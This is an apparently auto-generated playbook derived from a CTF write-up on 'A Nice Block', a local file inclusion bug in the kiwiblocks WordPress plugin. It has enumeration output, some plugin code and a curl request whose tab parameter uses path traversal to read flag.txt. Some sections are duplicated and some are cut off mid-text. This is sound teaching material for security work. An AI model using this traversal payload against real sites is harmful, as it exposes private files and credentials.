# A Nice Block

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D1C7F6C61F1BA97C`
> Repository: siunam321/CTF-Writeups
> Original path: Patchstack-Alliance-CTF-S02E01/A-Nice-Block/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/A-Nice-Block/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Patchstack Alliance CTF S 02 E 01
**Difficulty:** 

## Description

20 solves / 100 points Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

20 solves / 100 points Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for A Nice Block and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation

## Tools

curl, file, docker

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: Throughout this CTF, it's recommended that in all challenges we first look at what plugins/themes are installed. To automate this process, the challenge authors used GNU make and WP-CLI to set up the WordPress site. The Makefile located in path server-given/docker/wordpress/toolbox/Makefile: In here, this WordPress site has installed a plugin called kiwiblocks, which is located in path server-given/challenge-custom/kiwiblocks. To debug this plugin more

```php
// Exit if accessed directly.
if ( ! defined( 'ABSPATH' ) ) {
    exit;
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/A-Nice-Block)-[2025.02.23|16:11:08(HKT)]
└> file attachment.zip                 
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/A-Nice-Block)-[2025.02.23|16:11:09(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh  
  inflating: server-given/Makefile   
   creating: server-given/challenge-custom/
 extracting: server-given/challenge-custom/flag.txt  
[...]
  inflating: server-given/Dockerfile  
  inflating: server-given/.env       
  inflating: server-given/docker-compose.yml
...
[...]
    $(WP_CLI) plugin activate kiwiblocks
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/A-Nice-Block/server-given/challenge-custom)-[2025.02.23|16:55:37(HKT)]
└> cd server-given/challenge-custom; zip -r kiwiblocks.zip kiwiblocks
  adding: kiwiblocks/ (stored 0%)
  adding: kiwiblocks/src/ (stored 0%)
  adding: kiwiblocks/src/global.js (deflated 70%)
  [...]
...
class Kiwiblocks_Bordered extends Kiwiblocks_Block{
    [...]
    function __construct(){
        $this->name = 'bor

### exploitation: Exploitation

Armed with the above information, we can get the flag via sending the following GET request: Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/A-Nice-Block)-[2025.02.24|18:58:45(HKT)]
└> curl --get http://{target_ip}:9100/wp-content/plugins/kiwiblocks/src/admin-panel/views/panel.php --data 'tab=../../../../../../../../../../../../flag.txt'
Kiwiblocks

    <REDACTED_FLAG>
```

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Patchstack-Alliance-CTF-S02E01/A-Nice-Block/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/A-Nice-Block/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
